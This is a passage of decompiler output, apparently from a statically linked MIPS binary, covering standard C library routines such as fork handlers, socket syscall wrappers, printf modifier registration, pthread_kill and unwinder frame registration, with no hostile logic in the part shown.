    else {
      __lll_lock_wake_private(unaff_s3 + -0x7890);
      (*(code *)*unaff_s1)();
    }
    SYNC(0);
    iVar5 = *(int *)(unaff_s3 + -0x7890);
    if (iVar5 == 0) {
      *(undefined4 *)(unaff_s3 + -0x7890) = 1;
      SYNC(0);
    }
    SYNC(0);
    uVar8 = uVar7;
    if (iVar5 == 0) {
      uVar6 = *(uint *)(puVar3 + -0x7880);
      iVar5 = *(int *)(puVar3 + -0x7878);
    }
    else {
      __lll_lock_wait_private(unaff_s3 + -0x7890);
      uVar6 = *(uint *)(puVar3 + -0x7880);
      iVar5 = *(int *)(puVar3 + -0x7878);
    }
    goto LAB_00415974;
  }
  goto LAB_00415938;
}

// ---- __run_postfork_handlers @ 00415ae0 ----

void __run_postfork_handlers(int param_1,int param_2,uint param_3,uint param_4)

{
  bool bVar1;
  undefined *puVar2;
  undefined *puVar3;
  uint *puVar4;
  int iVar5;
  undefined *puVar6;
  undefined *puVar7;
  uint uVar8;
  undefined *puVar9;
  int iVar10;
  int iVar11;
  uint uVar12;
  code *pcVar13;
  
  puVar2 = PTR_004a5304;
  puVar7 = *(undefined **)(PTR_004a5304 + -0x7880);
  if (puVar7 != (undefined *)0x0) {
    puVar9 = (undefined *)0x0;
    puVar6 = PTR_004a5304 + -0x7880;
LAB_00415b44:
    iVar10 = (int)puVar9 * 0x18;
    iVar11 = *(int *)(puVar6 + 8) + iVar10;
    uVar12 = *(uint *)(iVar11 + 0x14);
    uVar8 = *(uint *)(iVar11 + 0x10);
    if ((uVar12 <= param_4) && ((uVar12 != param_4 || (uVar8 <= param_3)))) {
      puVar3 = PTR_004a5304;
      if (param_2 != 0) goto LAB_00415bb4;
      if (param_1 == 1) {
        if (*(code **)(iVar11 + 8) != (code *)0x0) {
          (**(code **)(iVar11 + 8))();
          goto LAB_00415c98;
        }
      }
      else if ((param_1 == 2) && (*(code **)(iVar11 + 4) != (code *)0x0)) {
        (**(code **)(iVar11 + 4))();
LAB_00415c98:
        puVar7 = *(undefined **)(puVar2 + -0x7880);
        if (puVar7 <= puVar9) goto LAB_00415c2c;
        goto LAB_00415ca8;
      }
LAB_00415b8c:
      puVar9 = puVar9 + 1;
      bVar1 = puVar9 < puVar7;
LAB_00415b90:
      if (!bVar1) goto LAB_00415cdc;
      puVar7 = *(undefined **)(puVar2 + -0x7880);
      if (puVar9 < puVar7) goto LAB_00415b44;
      puVar6 = puVar9;
      puVar3 = (undefined *)__libc_dynarray_at_failure(puVar7);
LAB_00415bb4:
      SYNC(0);
      iVar5 = *(int *)(puVar3 + -0x7890);
      *(undefined4 *)(puVar3 + -0x7890) = 0;
      if (iVar5 < 2) {
        if (param_1 == 1) goto LAB_00415d88;
LAB_00415be0:
        if (param_1 == 2) {
          pcVar13 = *(code **)(iVar11 + 4);
          goto joined_r0x00415d8c;
        }
      }
      else {
        __lll_lock_wake_private(puVar3 + -0x7890);
        if (param_1 != 1) goto LAB_00415be0;
LAB_00415d88:
        pcVar13 = *(code **)(iVar11 + 8);
joined_r0x00415d8c:
        if (pcVar13 != (code *)0x0) {
          (*pcVar13)();
        }
      }
      SYNC(0);
      iVar5 = *(int *)(puVar3 + -0x7890);
      if (iVar5 == 0) {
        *(undefined4 *)(puVar3 + -0x7890) = 1;
        SYNC(0);
      }
      SYNC(0);
      if (iVar5 != 0) {
        __lll_lock_wait_private(puVar3 + -0x7890);
      }
      puVar7 = *(undefined **)(puVar2 + -0x7880);
      if (puVar9 < puVar7) {
LAB_00415ca8:
        iVar5 = *(int *)(puVar6 + 8);
        iVar10 = iVar5 + iVar10;
        if ((*(uint *)(iVar10 + 0x10) == uVar8) && (*(uint *)(iVar10 + 0x14) == uVar12))
        goto LAB_00415b8c;
      }
      else {
LAB_00415c2c:
        if (puVar7 == (undefined *)0x0) goto LAB_00415cdc;
        iVar5 = *(int *)(puVar6 + 8);
      }
      puVar4 = (uint *)(iVar5 + 0x10);
      puVar9 = (undefined *)0x0;
      while (puVar4[1] <= uVar12) {
        if ((puVar4[1] == uVar12) && (uVar8 < *puVar4)) {
          bVar1 = puVar9 < puVar7;
          goto LAB_00415b90;
        }
        puVar9 = puVar9 + 1;
        puVar4 = puVar4 + 6;
        if (puVar7 <= puVar9) goto LAB_00415cdc;
      }
      bVar1 = puVar9 < puVar7;
      goto LAB_00415b90;
    }
  }
LAB_00415cdc:
  puVar2 = PTR_004a5304;
  if (param_2 != 0) {
    SYNC(0);
    iVar10 = *(int *)(PTR_004a5304 + -0x7890);
    *(undefined4 *)(PTR_004a5304 + -0x7890) = 0;
    if (1 < iVar10) {
      __lll_lock_wake_private(puVar2 + -0x7890);
      return;
    }
  }
  return;
}

// ---- __libc_atfork_freemem @ 00415e44 ----

void __libc_atfork_freemem(void)

{
  undefined *puVar1;
  undefined *puVar2;
  int iVar3;
  undefined *puVar4;
  
  puVar1 = PTR_004a5304;
  SYNC(0);
  iVar3 = *(int *)(PTR_004a5304 + -0x7890);
  if (iVar3 == 0) {
    *(undefined4 *)(PTR_004a5304 + -0x7890) = 1;
    SYNC(0);
  }
  SYNC(0);
  if (iVar3 != 0) {
    __lll_lock_wait_private(puVar1 + -0x7890);
  }
  puVar2 = PTR_004a5304;
  puVar4 = PTR_004a5304 + -0x7870;
  if (*(undefined **)(PTR_004a5304 + -0x7878) != puVar4) {
    free(*(undefined **)(PTR_004a5304 + -0x7878));
  }
  *(undefined4 *)(puVar2 + -0x7880) = 0;
  *(undefined **)(puVar2 + -0x7878) = puVar4;
  *(undefined4 *)(puVar2 + -0x787c) = 0x30;
  SYNC(0);
  iVar3 = *(int *)(puVar1 + -0x7890);
  *(undefined4 *)(puVar1 + -0x7890) = 0;
  if (1 < iVar3) {
    __lll_lock_wake_private(puVar1 + -0x7890);
    return;
  }
  return;
}

// ---- connect @ 00419590 ----

int connect(int __fd,sockaddr *__addr,socklen_t __len)

{
  uint uVar1;
  undefined4 uVar2;
  int iVar3;
  int iVar4;
  int in_a3;
  undefined4 in_HW_ULR;
  
  iVar3 = getHWRegister(in_HW_ULR);
  if (*(int *)(iVar3 + -0x74e0) == 0) {
    uVar1 = 0x104a;
    syscall(0);
    if (in_a3 != 0) {
      uVar1 = 0xffffefb6;
    }
    iVar3 = -uVar1;
    if (0xfffff000 < uVar1) {
      iVar4 = getHWRegister(in_HW_ULR);
      uVar1 = 0xffffffff;
      *(int *)(PTR_004a5fac + iVar4) = iVar3;
    }
    return uVar1;
  }
  uVar2 = __pthread_enable_asynccancel();
  uVar1 = 0x104a;
  syscall(0);
  if (in_a3 != 0) {
    uVar1 = 0xffffefb6;
  }
  iVar3 = -uVar1;
  if (0xfffff000 < uVar1) {
    __addr = (sockaddr *)getHWRegister(in_HW_ULR);
    uVar1 = 0xffffffff;
    *(int *)(PTR_004a5fac + (int)__addr) = iVar3;
  }
  __pthread_disable_asynccancel(uVar2,__addr,__len);
  return uVar1;
}

// ---- recvfrom @ 00419ab0 ----

ssize_t recvfrom(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t *__addr_len)

{
  undefined4 uVar1;
  uint uVar2;
  int iVar3;
  int iVar4;
  undefined4 in_HW_ULR;
  undefined8 uVar5;
  
  iVar3 = getHWRegister(in_HW_ULR);
  if (*(int *)(iVar3 + -0x74e0) == 0) {
    uVar5 = __mips_syscall6();
    uVar2 = (uint)uVar5;
    if ((int)((ulonglong)uVar5 >> 0x20) != 0) {
      uVar2 = -uVar2;
    }
    iVar3 = -uVar2;
    if (0xfffff000 < uVar2) {
      iVar4 = getHWRegister(in_HW_ULR);
      uVar2 = 0xffffffff;
      *(int *)(PTR_004a5fac + iVar4) = iVar3;
    }
    return uVar2;
  }
  uVar1 = __pthread_enable_asynccancel();
  uVar5 = __mips_syscall6(__fd,__buf,__n,__flags,__addr,__addr_len,0x1050);
  uVar2 = (uint)uVar5;
  if ((int)((ulonglong)uVar5 >> 0x20) != 0) {
    uVar2 = -uVar2;
  }
  iVar3 = -uVar2;
  if (0xfffff000 < uVar2) {
    iVar4 = getHWRegister(in_HW_ULR);
    uVar2 = 0xffffffff;
    *(int *)(PTR_004a5fac + iVar4) = iVar3;
  }
  __pthread_disable_asynccancel(uVar1);
  return uVar2;
}

// ---- sendto @ 00419d40 ----

ssize_t sendto(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t __addr_len)

{
  undefined4 uVar1;
  uint uVar2;
  int iVar3;
  int iVar4;
  undefined4 in_HW_ULR;
  undefined8 uVar5;
  
  iVar3 = getHWRegister(in_HW_ULR);
  if (*(int *)(iVar3 + -0x74e0) == 0) {
    uVar5 = __mips_syscall6();
    uVar2 = (uint)uVar5;
    if ((int)((ulonglong)uVar5 >> 0x20) != 0) {
      uVar2 = -uVar2;
    }
    iVar3 = -uVar2;
    if (0xfffff000 < uVar2) {
      iVar4 = getHWRegister(in_HW_ULR);
      uVar2 = 0xffffffff;
      *(int *)(PTR_004a5fac + iVar4) = iVar3;
    }
    return uVar2;
  }
  uVar1 = __pthread_enable_asynccancel();
  uVar5 = __mips_syscall6(__fd,__buf,__n,__flags,__addr,__addr_len,0x1054);
  uVar2 = (uint)uVar5;
  if ((int)((ulonglong)uVar5 >> 0x20) != 0) {
    uVar2 = -uVar2;
  }
  iVar3 = -uVar2;
  if (0xfffff000 < uVar2) {
    iVar4 = getHWRegister(in_HW_ULR);
    uVar2 = 0xffffffff;
    *(int *)(PTR_004a5fac + iVar4) = iVar3;
  }
  __pthread_disable_asynccancel(uVar1);
  return uVar2;
}

// ---- socket @ 0041a0cc ----

int socket(int __domain,int __type,int __protocol)

{
  int iVar1;
  int in_a3;
  
  syscall(0);
  if (in_a3 == 0) {
    return 0x1057;
  }
  iVar1 = (*(code *)PTR___syscall_error_004a55dc)();
  return iVar1;
}

// ---- __isoc23_strtoul @ 0041dcbc ----

void __isoc23_strtoul(void)

{
  undefined4 in_HW_ULR;
  
  getHWRegister(in_HW_ULR);
  ____strtoul_l_internal();
  return;
}

// ---- __isoc23_strtoul_l @ 0041e35c ----

void __isoc23_strtoul_l(void)

{
  ____strtoul_l_internal();
  return;
}

// ---- _Fork @ 0042fbc0 ----

uint _Fork(void)

{
  int iVar1;
  uint uVar2;
  undefined4 in_HW_ULR;
  undefined8 uVar3;
  
  iVar1 = getHWRegister(in_HW_ULR);
  uVar3 = __mips_syscall5(0x1200012,0,0,0,iVar1 + -0x7478,0x1018);
  uVar2 = (uint)uVar3;
  if ((int)((ulonglong)uVar3 >> 0x20) != 0) {
    uVar2 = -uVar2;
  }
  if (uVar2 < 0xfffff001) {
    if (uVar2 == 0) {
      iVar1 = getHWRegister(in_HW_ULR);
      *(int *)(iVar1 + -0x7474) = iVar1 + -0x7474;
      syscall(0);
    }
    return uVar2;
  }
  iVar1 = getHWRegister(in_HW_ULR);
  *(uint *)(PTR_004a5fac + iVar1) = -uVar2;
  return 0xffffffff;
}

// ---- expand_dynamic_string_token @ 004339ac ----

void expand_dynamic_string_token(int param_1,undefined4 param_2)

{
  undefined *puVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  int iVar5;
  uint uVar6;
  
  iVar2 = _dl_dst_count(param_2);
  puVar1 = PTR_strlen_004a5348;
  if (iVar2 == 0) {
    (*(code *)PTR_strdup_004a5aa8)(param_2);
    return;
  }
  iVar3 = (*(code *)PTR_strlen_004a5348)(param_2);
  if (*(int *)(param_1 + 0x29c) == 0) {
    if (**(char **)(param_1 + 4) != '\0') {
      __libc_assert_fail(PTR_translit_to_tbl_872__004a5400 + -0x7f94,PTR_LAB_004a5340 + 0x7cd4,0x187
                         ,PTR_translit_to_tbl_872__004a5400 + -0x7a1c);
    }
    iVar5 = _dl_get_origin();
    *(int *)(param_1 + 0x29c) = iVar5;
    if (0xfffffffd < iVar5 - 1U) {
      uVar4 = 0;
      goto LAB_00433a5c;
    }
  }
  else {
    uVar4 = 0;
    if (*(int *)(param_1 + 0x29c) == -1) goto LAB_00433a5c;
  }
  uVar4 = (*(code *)puVar1)();
LAB_00433a5c:
  uVar6 = *(uint *)PTR__dl_platformlen_004a5880;
  if (uVar6 < 0x14) {
    uVar6 = 0x14;
  }
  if (uVar6 < uVar4) {
    uVar6 = uVar4;
  }
  iVar2 = (*(code *)PTR_malloc_004a5344)((uVar6 - 4) * iVar2 + iVar3 + 1);
  if (iVar2 != 0) {
    _dl_dst_substitute(param_1,param_2,iVar2);
    return;
  }
  return;
}

// ---- register_printf_modifier @ 00452c00 ----

undefined4 register_printf_modifier(uint *param_1)

{
  undefined *puVar1;
  undefined *puVar2;
  uint uVar3;
  undefined4 *puVar4;
  int iVar5;
  undefined4 uVar6;
  uint *puVar7;
  undefined4 in_HW_ULR;
  
  puVar1 = PTR_004a5304;
  uVar3 = *param_1;
  puVar7 = param_1;
  if (uVar3 == 0) {
LAB_00452c5c:
    uVar6 = 0x16;
LAB_00452c60:
    iVar5 = getHWRegister(in_HW_ULR);
    *(undefined4 *)(PTR_004a5fac + iVar5) = uVar6;
    return 0xffffffff;
  }
  do {
    puVar7 = puVar7 + 1;
    if (0xff < uVar3) goto LAB_00452c5c;
    uVar3 = *puVar7;
  } while (uVar3 != 0);
  uVar6 = 0x1c;
  if (*(int *)(PTR_004a5304 + -0x709c) - 0x10U < 8) goto LAB_00452c60;
  SYNC(0);
  iVar5 = *(int *)(PTR_004a5304 + -0x7098);
  if (iVar5 == 0) {
    *(undefined4 *)(PTR_004a5304 + -0x7098) = 1;
    SYNC(0);
  }
  SYNC(0);
  if (iVar5 != 0) {
    (*(code *)PTR___lll_lock_wait_private_004a5308)(puVar1 + -0x7098);
  }
  puVar2 = PTR___printf_modifier_table_004a5940;
  if (*(int *)PTR___printf_modifier_table_004a5940 == 0) {
    iVar5 = (*(code *)PTR_calloc_004a544c)(0xff,4);
    *(int *)puVar2 = iVar5;
    if (iVar5 != 0) goto LAB_00452cf4;
  }
  else {
LAB_00452cf4:
    puVar4 = (undefined4 *)(*(code *)PTR_malloc_004a5344)(((int)puVar7 - (int)param_1) + 8);
    if (puVar4 != (undefined4 *)0x0) {
      uVar3 = *(uint *)(puVar1 + -0x709c);
      uVar6 = *(undefined4 *)(*(int *)puVar2 + (uint)(byte)*param_1 * 4);
      *(uint *)(puVar1 + -0x709c) = uVar3 + 1;
      puVar4[1] = 1 << (uVar3 & 0x1f);
      *puVar4 = uVar6;
      wmemcpy((wchar_t *)(puVar4 + 2),(wchar_t *)(param_1 + 1),(int)puVar7 - (int)param_1 >> 2);
      uVar6 = puVar4[1];
      *(undefined4 **)(*(int *)puVar2 + (uint)(byte)*param_1 * 4) = puVar4;
      goto LAB_00452d70;
    }
  }
  uVar6 = 0xffffffff;
LAB_00452d70:
  SYNC(0);
  iVar5 = *(int *)(puVar1 + -0x7098);
  *(undefined4 *)(puVar1 + -0x7098) = 0;
  if (iVar5 < 2) {
    return uVar6;
  }
  (*(code *)PTR___lll_lock_wake_private_004a5310)(puVar1 + -0x7098);
  return uVar6;
}

// ---- __handle_registered_modifier_mb @ 00452ddc ----

undefined4 __handle_registered_modifier_mb(undefined4 *param_1,int param_2)

{
  uint *puVar1;
  byte *pbVar2;
  uint *puVar3;
  int iVar4;
  uint uVar5;
  int *piVar6;
  byte *pbVar7;
  byte *pbVar8;
  int iVar9;
  int iVar10;
  byte *pbVar11;
  byte *pbVar12;
  
  pbVar8 = (byte *)*param_1;
  piVar6 = *(int **)(*(int *)PTR___printf_modifier_table_004a5940 + (uint)*pbVar8 * 4);
  if (piVar6 == (int *)0x0) {
    return 1;
  }
  pbVar7 = pbVar8 + 1;
  pbVar11 = (byte *)0x0;
  iVar9 = 0;
  iVar10 = 0;
  do {
    pbVar12 = pbVar11;
    if (pbVar8[1] == 0) {
      while (piVar6[2] != 0) {
        piVar6 = (int *)*piVar6;
        if (piVar6 == (int *)0x0) goto LAB_00452ec8;
      }
      iVar4 = (int)pbVar7 - (int)pbVar8;
      pbVar2 = pbVar7;
    }
    else {
LAB_00452e2c:
      pbVar11 = pbVar7;
      puVar1 = (uint *)(piVar6 + 2);
      uVar5 = (uint)pbVar8[1];
      do {
        puVar3 = puVar1;
        if (*puVar3 == 0) {
          if ((int)pbVar11 - (int)pbVar8 <= iVar9) goto LAB_00452e84;
          iVar10 = piVar6[1];
          piVar6 = (int *)*piVar6;
          pbVar12 = pbVar11;
          iVar9 = (int)pbVar11 - (int)pbVar8;
          if (piVar6 != (int *)0x0) goto LAB_00452e2c;
          goto LAB_00452ec8;
        }
        pbVar11 = pbVar11 + 1;
        if (uVar5 != *puVar3) goto LAB_00452e84;
        uVar5 = (uint)*pbVar11;
        puVar1 = puVar3 + 1;
      } while (uVar5 != 0);
      iVar4 = (int)pbVar11 - (int)pbVar8;
      pbVar2 = pbVar11;
      pbVar11 = pbVar12;
      if (puVar3[1] != 0) {
LAB_00452e84:
        piVar6 = (int *)*piVar6;
        pbVar11 = pbVar12;
        if (piVar6 == (int *)0x0) break;
        goto LAB_00452e2c;
      }
    }
    if (iVar9 < iVar4) {
      iVar10 = piVar6[1];
      iVar9 = iVar4;
      pbVar11 = pbVar2;
    }
    piVar6 = (int *)*piVar6;
  } while (piVar6 != (int *)0x0);
LAB_00452ec8:
  if (iVar10 != 0) {
    *(ushort *)(param_2 + 0xe) = (ushort)iVar10 | *(ushort *)(param_2 + 0xe);
    *param_1 = pbVar11;
    return 0;
  }
  return 1;
}

// ---- __handle_registered_modifier_wc @ 00452f20 ----

undefined4 __handle_registered_modifier_wc(int *param_1,int param_2)

{
  int *piVar1;
  int *piVar2;
  int *piVar3;
  int iVar4;
  int *piVar5;
  int *piVar6;
  int *piVar7;
  int iVar8;
  int iVar9;
  int *piVar10;
  
  piVar7 = (int *)*param_1;
  piVar5 = *(int **)(*(int *)PTR___printf_modifier_table_004a5940 + *piVar7 * 4);
  if (piVar5 == (int *)0x0) {
    return 1;
  }
  piVar6 = piVar7 + 1;
  piVar10 = (int *)0x0;
  iVar8 = 0;
  iVar9 = 0;
  while (piVar7[1] == 0) {
    while (piVar5[2] != 0) {
      piVar5 = (int *)*piVar5;
      if (piVar5 == (int *)0x0) goto LAB_00452fc8;
    }
    iVar4 = (int)piVar6 - (int)piVar7;
    piVar2 = piVar6;
LAB_00452ff8:
    if (iVar8 < iVar4 >> 2) {
      iVar9 = piVar5[1];
      iVar8 = iVar4 >> 2;
      piVar10 = piVar2;
    }
LAB_00452fbc:
    piVar5 = (int *)*piVar5;
    if (piVar5 == (int *)0x0) goto LAB_00452fc8;
  }
  do {
    piVar2 = piVar6;
    piVar1 = piVar5 + 2;
    iVar4 = piVar7[1];
    do {
      piVar3 = piVar1;
      if (*piVar3 == 0) {
        iVar4 = (int)piVar2 - (int)piVar7 >> 2;
        if (iVar4 <= iVar8) goto LAB_00452fd8;
        iVar9 = piVar5[1];
        iVar8 = iVar4;
        piVar10 = piVar2;
        goto LAB_00452fbc;
      }
      piVar2 = piVar2 + 1;
      if (*piVar3 != iVar4) goto LAB_00452fd8;
      iVar4 = *piVar2;
      piVar1 = piVar3 + 1;
    } while (iVar4 != 0);
    iVar4 = (int)piVar2 - (int)piVar7;
    if (piVar3[1] == 0) goto LAB_00452ff8;
LAB_00452fd8:
    piVar5 = (int *)*piVar5;
  } while (piVar5 != (int *)0x0);
LAB_00452fc8:
  if (iVar9 != 0) {
    *(ushort *)(param_2 + 0xe) = (ushort)iVar9 | *(ushort *)(param_2 + 0xe);
    *param_1 = (int)piVar10;
    return 0;
  }
  return 1;
}

// ---- _IO_switch_to_main_wget_area @ 00454280 ----

void _IO_switch_to_main_wget_area(uint *param_1)

{
  undefined4 *puVar1;
  undefined4 uVar2;
  undefined4 uVar3;
  undefined4 uVar4;
  undefined4 uVar5;
  
  puVar1 = (undefined4 *)param_1[0x17];
  uVar2 = puVar1[8];
  uVar4 = puVar1[1];
  uVar5 = puVar1[10];
  uVar3 = puVar1[2];
  *param_1 = *param_1 & 0xfffffeff;
  puVar1[1] = uVar5;
  puVar1[10] = uVar4;
  puVar1[2] = uVar2;
  puVar1[8] = uVar3;
  *puVar1 = uVar2;
  return;
}

// ---- _IO_switch_to_wget_mode @ 00454b1c ----

undefined4 _IO_switch_to_wget_mode(uint *param_1)

{
  int iVar1;
  uint uVar2;
  uint *puVar3;
  uint uVar4;
  
  puVar3 = (uint *)param_1[0x17];
  uVar4 = puVar3[4];
  if (puVar3[3] < uVar4) {
    iVar1 = (**(code **)(puVar3[0x22] + 0xc))(param_1,0xffffffff);
    if (iVar1 == -1) {
      return 0xffffffff;
    }
    puVar3 = (uint *)param_1[0x17];
    uVar4 = puVar3[4];
  }
  uVar2 = *param_1;
  if ((uVar2 & 0x100) == 0) {
    puVar3[2] = puVar3[6];
    if (puVar3[1] < uVar4) {
      puVar3[1] = uVar4;
    }
  }
  else {
    puVar3[2] = puVar3[9];
  }
  *puVar3 = uVar4;
  puVar3[5] = uVar4;
  puVar3[3] = uVar4;
  *param_1 = uVar2 & 0xfffff7ff;
  return 0;
}

// ---- __pthread_kill_implementation.constprop.0 @ 00458050 ----
undefined4
__pthread_kill_implementation_constprop_0
          (int param_1,undefined4 param_2,undefined4 param_3,int param_4)

{
  undefined *puVar1;
  int iVar2;
  undefined4 uVar3;
  undefined1 *puVar4;
  int *piVar5;
  undefined4 in_HW_ULR;
  undefined1 auStack_2c [16];
  int local_1c;
  
  puVar1 = PTR___stack_chk_guard_004a5300;
  local_1c = *(int *)PTR___stack_chk_guard_004a5300;
  iVar2 = getHWRegister(in_HW_ULR);
  if (param_1 == iVar2 + -0x74e0) {
    syscall(0);
    puVar4 = (undefined1 *)0x107e;
    if (param_4 != 0) {
      puVar4 = (undefined1 *)0xffffef82;
    }
    uVar3 = (*(code *)PTR_getpid_004a54f0)();
    syscall(0);
  }
  else {
    puVar4 = auStack_2c;
    syscall(0);
    piVar5 = (int *)(param_1 + 0x48c);
    SYNC(0);
    if (*piVar5 == 0) {
      *piVar5 = 1;
      SYNC(0);
    }
    else {
      (*(code *)PTR___lll_lock_wait_private_004a5308)
                (piVar5,PTR_BYTE_ARRAY_0048ffe5_27__004a5330 + -0x3610,puVar4);
    }
    if (*(char *)(param_1 + 0x489) == '\0') {
      (*(code *)PTR_getpid_004a54f0)();
      syscall(0);
    }
    SYNC(0);
    iVar2 = *piVar5;
    *piVar5 = 0;
    if (1 < iVar2) {
      (*(code *)PTR___lll_lock_wake_private_004a5310)(piVar5);
    }
    uVar3 = 3;
    param_2 = 0;
    syscall(0);
  }
  if (local_1c != *(int *)puVar1) {
    (*(code *)PTR___stack_chk_fail_004a55d0)(uVar3,puVar4,param_2);
    uVar3 = __pthread_kill_implementation_constprop_0();
    return uVar3;
  }
  return 0;
}

// ---- __pthread_kill_internal @ 00458234 ----

void __pthread_kill_internal(void)

{
  __pthread_kill_implementation_constprop_0();
  return;
}

// ---- pthread_kill @ 00458250 ----

int pthread_kill(pthread_t __threadid,int __signo)

{
  int iVar1;
  
  if (1 < __signo - 0x20U) {
    iVar1 = __pthread_kill_implementation_constprop_0();
    return iVar1;
  }
  return 0x16;
}

// ---- btree_handle_root_split.part.0 @ 0046ee98 ----

void btree_handle_root_split_part_0(undefined4 param_1,int *param_2,int *param_3)

{
  undefined4 *puVar1;
  int iVar2;
  undefined4 *puVar3;
  undefined4 *puVar4;
  undefined4 *puVar5;
  undefined4 uVar6;
  int iVar7;
  undefined4 uVar8;
  undefined4 uVar9;
  
  iVar2 = btree_allocate_node(param_1,*(int *)(*param_2 + 8) == 0);
  iVar7 = *param_2;
  *(undefined4 *)(iVar2 + 4) = *(undefined4 *)(iVar7 + 4);
  puVar4 = (undefined4 *)(iVar7 + 0xc);
  puVar1 = (undefined4 *)(iVar2 + 0xc);
  do {
    puVar5 = puVar1;
    puVar3 = puVar4;
    puVar4 = puVar3 + 4;
    uVar9 = puVar3[1];
    uVar8 = puVar3[2];
    uVar6 = puVar3[3];
    *puVar5 = *puVar3;
    puVar5[1] = uVar9;
    puVar5[2] = uVar8;
    puVar5[3] = uVar6;
    puVar1 = puVar5 + 4;
  } while (puVar4 != (undefined4 *)(iVar7 + 0x7c));
  uVar6 = puVar3[5];
  puVar5[4] = *puVar4;
  puVar5[5] = uVar6;
  *(int *)(iVar7 + 0x10) = iVar2;
  *(undefined4 *)(iVar7 + 0xc) = 0xffffffff;
  *(undefined4 *)(iVar7 + 8) = 0;
  *(undefined4 *)(iVar7 + 4) = 1;
  *param_3 = iVar7;
  *param_2 = iVar2;
  return;
}

// ---- __deregister_frame_info_bases.part.0 @ 00470444 ----

int __deregister_frame_info_bases_part_0(undefined4 param_1)

{
  int iVar1;
  uint uVar2;
  int local_18;
  int local_14;
  
  iVar1 = btree_remove(PTR_004a5304 + -0x6e94,param_1);
  if (iVar1 == 0) {
    if (PTR_004a5304[-0x6e98] == '\0') {
      iVar1 = (*(code *)PTR_abort_004a5334)();
      return iVar1;
    }
  }
  else {
    get_pc_range(iVar1,&local_18);
    if (local_18 == local_14) {
      uVar2 = *(uint *)(iVar1 + 0x10);
    }
    else {
      btree_remove(PTR_004a5304 + -0x6e88);
      uVar2 = *(uint *)(iVar1 + 0x10);
    }
    if ((uVar2 & 1) != 0) {
      (*(code *)PTR_free_004a534c)(*(undefined4 *)(iVar1 + 0xc));
      return iVar1;
    }
  }
  return iVar1;
}

// ---- __register_frame_info_bases @ 00470f04 ----

void __register_frame_info_bases
               (int *param_1,undefined4 *param_2,undefined4 param_3,undefined4 param_4)

{
  undefined *puVar1;
  int local_18;
  int local_14;
  
  if ((param_1 != (int *)0x0) && (*param_1 != 0)) {
    *param_2 = 0xffffffff;
    param_2[1] = param_3;
    puVar1 = PTR_004a5304;
    param_2[2] = param_4;
    param_2[3] = param_1;
    param_2[4] = 0x7f8;
    btree_insert_isra_0(puVar1 + -0x6e94,param_1,1,param_2);
    get_pc_range(param_2,&local_18);
    btree_insert_isra_0(PTR_004a5304 + -0x6e88,local_18,local_14 - local_18,param_2);
    return;
  }
  return;
}

// ---- __register_frame_info @ 00470fd8 ----

void __register_frame_info(int *param_1,undefined4 *param_2)

{
  undefined *puVar1;
  int local_18;
  int local_14;
  
  if ((param_1 != (int *)0x0) && (*param_1 != 0)) {
    puVar1 = PTR_004a5304 + -0x6e94;
    *param_2 = 0xffffffff;
    param_2[3] = param_1;
    param_2[4] = 0x7f8;
    param_2[1] = 0;
    param_2[2] = 0;
    btree_insert_isra_0(puVar1,param_1,1,param_2);
    get_pc_range(param_2,&local_18);
    btree_insert_isra_0(PTR_004a5304 + -0x6e88,local_18,local_14 - local_18,param_2);
    return;
  }
  return;
}

// ---- __register_frame @ 004710a4 ----

void __register_frame(int *param_1)

{
  undefined *puVar1;
  undefined4 *puVar2;
  int local_18;
  int local_14;
  
  if (*param_1 == 0) {
    return;
  }
  puVar2 = (undefined4 *)(*(code *)PTR_malloc_004a5344)(0x18);
  puVar2[3] = param_1;
  *puVar2 = 0xffffffff;
  puVar1 = PTR_004a5304;
  puVar2[4] = 0x7f8;
  puVar2[1] = 0;
  puVar2[2] = 0;
  btree_insert_isra_0(puVar1 + -0x6e94,param_1,1,puVar2);
  get_pc_range(puVar2,&local_18);
  btree_insert_isra_0(PTR_004a5304 + -0x6e88,local_18,local_14 - local_18,puVar2);
  return;
}

// ---- __register_frame_info_table_bases @ 00471184 ----

void __register_frame_info_table_bases
               (undefined4 param_1,undefined4 *param_2,undefined4 param_3,undefined4 param_4)

{
  undefined *puVar1;
  int local_18;
  int local_14;
  
  param_2[3] = param_1;
  *param_2 = 0xffffffff;
  param_2[1] = param_3;
  puVar1 = PTR_004a5304;
  param_2[2] = param_4;
  param_2[4] = 0x7fa;
  btree_insert_isra_0(puVar1 + -0x6e94,param_1,1,param_2);
  get_pc_range(param_2,&local_18);
  btree_insert_isra_0(PTR_004a5304 + -0x6e88,local_18,local_14 - local_18,param_2);
  return;
}

// ---- __register_frame_info_table @ 00471234 ----

void __register_frame_info_table(undefined4 param_1,undefined4 *param_2)

{
  undefined *puVar1;
  int local_18;
  int local_14;
  
  param_2[1] = 0;
  param_2[2] = 0;
  param_2[3] = param_1;
  *param_2 = 0xffffffff;
  puVar1 = PTR_004a5304;
  param_2[4] = 0x7fa;
  btree_insert_isra_0(puVar1 + -0x6e94,param_1,1,param_2);
  get_pc_range(param_2,&local_18);
  btree_insert_isra_0(PTR_004a5304 + -0x6e88,local_18,local_14 - local_18,param_2);
  return;
}

// ---- __register_frame_table @ 004712e4 ----

void __register_frame_table(undefined4 param_1)

{
  undefined *puVar1;
  undefined4 *puVar2;
  int local_18;
  int local_14;
  
  puVar2 = (undefined4 *)(*(code *)PTR_malloc_004a5344)(0x18);
  puVar2[3] = param_1;
  *puVar2 = 0xffffffff;
  puVar1 = PTR_004a5304;
  puVar2[4] = 0x7fa;
  puVar2[1] = 0;
  puVar2[2] = 0;
  btree_insert_isra_0(puVar1 + -0x6e94,param_1,1,puVar2);
  get_pc_range(puVar2,&local_18);
  btree_insert_isra_0(PTR_004a5304 + -0x6e88,local_18,local_14 - local_18,puVar2);
  return;
}

// ---- __deregister_frame_info_bases @ 004713b0 ----

undefined4 __deregister_frame_info_bases(int *param_1)

{
  undefined4 uVar1;
  
  if ((param_1 != (int *)0x0) && (*param_1 != 0)) {
    uVar1 = __deregister_frame_info_bases_part_0();
    return uVar1;
  }
  return 0;
}

// ---- __deregister_frame_info @ 004713e8 ----

undefined4 __deregister_frame_info(int *param_1)

{
  undefined4 uVar1;
  
  if ((param_1 != (int *)0x0) && (*param_1 != 0)) {
    uVar1 = __deregister_frame_info_bases_part_0();
    return uVar1;
  }
  return 0;
}

// ---- __deregister_frame @ 00471420 ----

void __deregister_frame(int *param_1)

{
  undefined4 uVar1;
  
  if (*param_1 == 0) {
    return;
  }
